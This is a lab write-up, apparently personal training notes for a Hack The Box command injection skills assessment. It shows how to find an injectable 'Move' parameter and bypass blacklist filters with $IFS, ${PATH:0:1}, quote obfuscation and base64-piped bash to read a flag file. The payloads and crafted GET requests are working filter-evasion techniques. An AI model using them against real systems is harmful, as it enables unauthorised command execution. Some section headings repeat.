```markdown
---
tags:
  - cpts
  - penetration-testing
  - command-injection
date: "2023-10-15"
status: complete
difficulty: advanced
---

# Skills Assessment - Command Injection

> **🎯 Objective:** Comprehensive practical scenario integrating all command injection techniques.

## Overview

This Skills Assessment represents a real-world penetration testing scenario that requires students to apply all the techniques learned throughout the Command Injection module. The challenge involves a web-based file manager application with command injection vulnerabilities that must be identified and exploited using advanced bypass techniques.

**Skills Tested:**
- Web application reconnaissance
- Command injection detection
- GET parameter manipulation
- Filter identification and bypass
- Multiple payload construction methods
- Tool integration (Burp Suite)

---

## Challenge Description

### Target Application: Web File Manager

**Question:** What is the content of '/flag.txt'?

**Initial Access:**
- **URL:** Target machine web interface
- **Credentials:** `guest:guest`
- **Application Type:** Web-based file management system

---

## Phase 1: Initial Access and Reconnaissance

### Initial Reconnaissance

After spawning the target machine, navigate to the website's root webpage and login with the provided credentials:

```bash
Username: guest
Password: guest
```

Once signed in to the web-based file manager, observe the available functionality:
- **File listing** - Multiple files and folders visible
- **File operations** - Four clickable buttons per file:
  - Preview
  - Copy to...
  - Direct link
  - Download

### Identify Attack Vector

The "Copy to..." button appears most promising for command injection because:
- Backend likely uses system commands (`mv`, `move`, `cp`)
- File operations typically involve OS-level commands
- Parameters are likely passed to shell commands

---

## Phase 2: Vulnerability Discovery

### Test Copy Functionality

Clicking "Copy to..." redirects to a new page with:
- **Two main options:** Copy and Move
- **Destination selection:** Folder chooser
- **URL parameters:** Visible in address bar

Testing the **Move** function without selecting destination folder produces error:

**Error Message Example:**
```
mv: cannot move 'source_file' to 'destination': No such file or directory
```

### Analyze Request Parameters

Using Burp Suite to intercept the Move request reveals two GET parameters:
- `to` - Destination path
- `from` - Source file

**Example Request:**
```http
GET /index.php?to=tmp&from=51459716.txt&finish=1&move=1 HTTP/1.1
```

### Injection Vector Identification

Testing various injection operators in both parameters:

| Operator | Result |
|----------|--------|
| `;`      | "Malicious request denied!" |
| `\|`     | "Malicious request denied!" |
| `&&`     | "Malicious request denied!" |
| `&`      | ✅ **Request passes** |

### Parameter Selection

Both `to` and `from` parameters can be used for injection since they both constitute the command being executed by the backend.

---

## Phase 3: Exploitation Development

### Payload Construction Requirements

To successfully read `/flag.txt`, we need to bypass:
- **Space filter** - Use `$IFS` or `%09`
- **Slash filter** - Use `${PATH:0:1}`
- **Command detection** - Use quote obfuscation

#### Method 1: Direct Command with Obfuscation
```bash
# Target command: cat /flag.txt
# Obfuscated: c"a"t /flag.txt
# With bypasses: c"a"t${IFS}${PATH:0:1}flag.txt
# With injection: ${IFS}&c"a"t${IFS}${PATH:0:1}flag.txt
# URL encoded: $IFS%26c"a"t$IFS${PATH:0:1}flag.txt
```

#### Method 2: Base64 Encoded Command
```bash
# Encode command
echo -n 'cat /flag.txt' | base64
# Result: Y2F0IC9mbGFnLnR4dA==

# Create payload
bash<<<$(base64 -d<<<Y2F0IC9mbGFnLnR4dA==)
# With obfuscation: b"a"sh<<<$(base64%09-d<<<Y2F0IC9mbGFnLnR4dA==)
# With injection: ${IFS}&b"a"sh<<<$(base64%09-d<<<Y2F0IC9mbGFnLnR4dA==)
# URL encoded: $IFS%26b"a"sh<<<$(base64%09-d<<<Y2F0IC9mbGFnLnR4dA==)
```

### Exploitation Execution

**Step 12: Burp Suite Setup**

1. **Configure Proxy:** Set FoxyProxy to "BURP" profile
2. **Intercept Request:** Click Move with no destination folder
3. **Send to Repeater:** Use Ctrl+R to send intercepted request

#### Execute Method 1 (Direct Command)

**Modified Request:**
```http
GET /index.php?to=tmp$IFS%26c"a"t$IFS${PATH:0:1}flag.txt&from=51459716.txt&finish=1&move=1 HTTP/1.1
```

#### Execute Method 2 (Base64 Encoded)

**Modified Request:**
```http
GET /index.php?to=tmp$IFS%26b"a"sh<<<$(base64%09-d<<<Y2F0IC9mbGFnLnR4dA==)&from=51459716.txt&finish=1&move=1 HTTP/1.1
```

### Flag Extraction

Both payloads will return the flag in the error message section of the HTTP response.

**Expected Flag:**
```
HTB{...}
```

---

## Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Command injection via GET parameters | Full system access | Critical |

### Misconfiguration Checklist
- [ ] Insufficient input validation
- [ ] Incomplete filter implementation
- [ ] Error information disclosure
- [ ] Direct command execution design

---

## Phase 3: Exploitation

### Attack Vector 1: Command Injection via GET Parameters
```bash
GET /index.php?to=tmp$IFS%26c"a"t$IFS${PATH:0:1}flag.txt&from=51459716.txt&finish=1&move=1 HTTP/1.1
```

### Attack Vector 2: Base64 Encoded Command Injection
```bash
GET /index.php?to=tmp$IFS%26b"a"sh<<<$(base64%09-d<<<Y2F0IC9mbGFnLnR4dA==)&from=51459716.txt&finish=1&move=1 HTTP/1.1
```

---

## Phase 4: Post-Exploitation

### Privilege Escalation Paths
N/A

### Persistence & Lateral Movement
N/A

---

## Exam Mental Model

```text
Initial Access --> Application Reconnaissance --> Function Analysis --> Injection Point Discovery --> Filter Testing --> Bypass Development --> Payload Construction --> Tool Integration --> Exploitation Execution --> Flag Extraction
```

> [!SUCCESS] Command Injection Rule of Thumb
> Always test for command injection in file operations and URL parameters.

---

## Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Command injection via GET parameters | Monitor error logs for suspicious commands | Implement strict input validation and parameterized operations |

---

## Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Systematic approach to testing all functions.
> 2. Understanding filter implementation flaws.
> 3. Multiple techniques for payload construction.
> 4. Effective use of Burp Suite.
> 5. Combining multiple evasion techniques.

---

## Related Topics

- [[Web Application Security]]
- [[Command Injection Techniques]]
- [[Burp Suite Usage]]

---

## Practice

- [ ] HTB Room: Web File Manager
- [ ] CTF Challenge: Command Injection
- [ ] Reproduce exploit manually without tools
```